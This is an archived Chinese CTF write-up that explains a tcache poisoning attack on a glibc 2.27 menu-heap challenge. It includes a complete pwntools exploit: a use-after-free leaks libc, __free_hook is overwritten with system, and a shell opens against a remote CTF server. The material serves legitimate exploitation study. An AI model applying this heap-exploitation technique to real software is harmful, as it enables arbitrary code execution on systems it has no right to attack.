---
title: LitCTF 2024 heap-2.27(Tcache attack啦)
author: L1nk
blog_name: Ocarina of Time
blog_url: https://li1nk3.github.io/
source_url: https://li1nk3.github.io/2025/04/11/LitCTF%202024%20heap-2.27
published_at: '2025-04-10'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- Tcache attack
summary: Tcache attack
license: 版权归原作者所有
content_hash: sha256:51a1565bac1b0f8f0e278864ae0ef69a04033809a1f8bac144344a75f4c2dcfa
---

> **原文标题**：LitCTF 2024 heap-2.27(Tcache attack啦)
> **作者 / 博客**：L1nk（[Ocarina of Time](https://li1nk3.github.io/)）
> **原文链接**：<https://li1nk3.github.io/2025/04/11/LitCTF%202024%20heap-2.27>
> **发布日期**：2025-04-10 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 0x00 前言

初见Tcache，好像没有想象中的难，所以这篇文章篇幅不太长，属于随便写写吧。
~~吐槽：这个甚至有点简单~~

# 0x01 速通思路

主要是一个 unsorted bin 来泄露 libc 基地址，然后利用 Tcache 来 malloc 任意地址，通过编辑堆这个功能组合成任意地址写，将 free_hook 写成 system, 然后 free 一个内容为 `binsh` 的堆

# 0x02 前置准备

题目给了 libc 文件，可以通过：

```bash
strings libc-2.27.so | grep 'ubuntu'
```

来找到合适的 libc 版本。版本为：`2.27-3ubuntu1.6_amd64`。patch 一下然后正式开始

# 0x03 分析一下

越来越懒了，现在打堆题都懒得 checksec 了：

![](./images/01.webp)

很多保护，但是不要紧，先看看 ida：

![](./images/02.webp)

经典菜单堆，大致看了一下，有 uaf：

![](./images/03.webp)

没有堆溢出啦，但是 2.27 中加入了 `Tcache` 一机制，`Tcache` 可以理解成没有大小的 `fast bin`。大致看一眼 [CTFWIKI Tcache attack](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/tcache-attack/) :

![](./images/04.webp)

![](./images/05.webp)

往下看呢就能找到利用方法，因为这里有 uaf 漏洞，我们可以直接对一个已经被 free 的堆块进行编进，所以就能很方便的将 `Tcache` 中的 fd 指针给修改掉，接着就可以实现 `malloc 到任何地址`，配合上程序中的修改功能，就能实现任意地址写。

# 0x04 exp:

```python
from pwn import *
from ctypes import *
from struct import pack

context.arch='amd64'
context.os = 'linux'
context.log_level = 'debug'
file='/mnt/c/Users/Z2023/Desktop/heap'
elf=ELF(file)
libc=ELF('/home/link/glibc-all-in-one/libs/2.27-3ubuntu1.6_amd64/libc-2.27.so')

choice = 0x001 #打远程时改成1
if choice:
    port= 28760
    polar='1.95.36.136'
    nss='node4.anna.nssctf.cn'
    buu='node5.buuoj.cn'
    gz='gz.imxbt.cn'
    p = remote(nss,port)  #打远程时修改ip和端口
else:
    p = process(file)

s       = lambda data               :p.send(data)
sl      = lambda data               :p.sendline(data)
sa      = lambda x,data             :p.sendafter(x, data)
sla     = lambda x,data             :p.sendlineafter(x, data)
r       = lambda num=4096           :p.recv(num)
rl      = lambda num=4096           :p.recvline(num)
ru      = lambda x                  :p.recvuntil(x)
itr     = lambda                    :p.interactive()
uu32    = lambda data               :u32(data.ljust(4,b'\x00'))
uu64    = lambda data               :u64(data.ljust(8,b'\x00'))
uru64   = lambda                    :uu64(ru('\x7f')[-6:])
leak    = lambda name               :log.success('{} = {}'.format(name, hex(eval(name))))
libc_os   = lambda x                :libc_base + x
libc_sym  = lambda x                :libc_os(libc.sym[x])
def get_sb():
    return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))

def debug(cmd=''):
        if choice==1:
                return
        gdb.attach(p,cmd)
        pause()

def malloc(index,size):
    sla('>>',b'1')
    sla('idx? ',str(index))
    sla('size? ',str(size))

def free(index):
    sla('>>',b'2')
    sla('idx? ',str(index))

def edit(index,content):
    sla('>>',b'4')
    sla('idx?',str(index))
    sla('content : \n',content)

def show(index):
    sla('>>',b'3')
    sla('idx? ',str(index))

malloc(0,0x10)
malloc(1,0x410)
malloc(2,0x10)

free(1)
show(1)
libc_base=uru64()-0x3ebca0
leak('libc_base')

sys,binsh=get_sb()

malloc(3,0x60)
malloc(4,0x60)

free(3)
edit(3,p64(libc_os(libc.sym['__free_hook'])))

malloc(5,0x60)
edit(5,b'/bin/sh\x00')
malloc(6,0x60)

edit(6,p64(sys))
# debug()
free(5)

itr()
```

1. 先是利用 unsorted bin 来泄露 libc 基地址（用作获取 system）
2. 然后就是申请两个堆块（第二个作为隔开 top chunk），将第一个堆块 free 掉，利用 uaf 漏洞直接修改此堆块的 fd 指针为 `__free_hook`

   ![](./images/06.webp)
3. 连续 malloc 两次 malloc 到 `__free_hook` 处，将其修改为 system 地址
4. 顺便编辑一下没用到的堆块，写入 `binsh`
5. 最后 free 掉内容为 `binsh` 的堆块

# 0x05 一些细节和Tcache的特性

值得注意的是，我们在修改被 free 的堆块的 fd 指针时不需要为 `__free_hook` 留出 `0x10` 的空间，原因是 Tcache 的特性：[Tcache](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/implementation/tcache/)

![](./images/07.webp)

所以直接覆盖为 `__free_hook` 即可。
这道题理论上劫持 `_malloc_hook` 为 `one_gadget` 也是可以的，但是考虑到栈帧的问题，也就是可能需要 `realloc` 来抬高栈帧，感觉有点麻烦，懒狗就没这样做，顺便也学多一个新的方法（打 `__free_hook`）
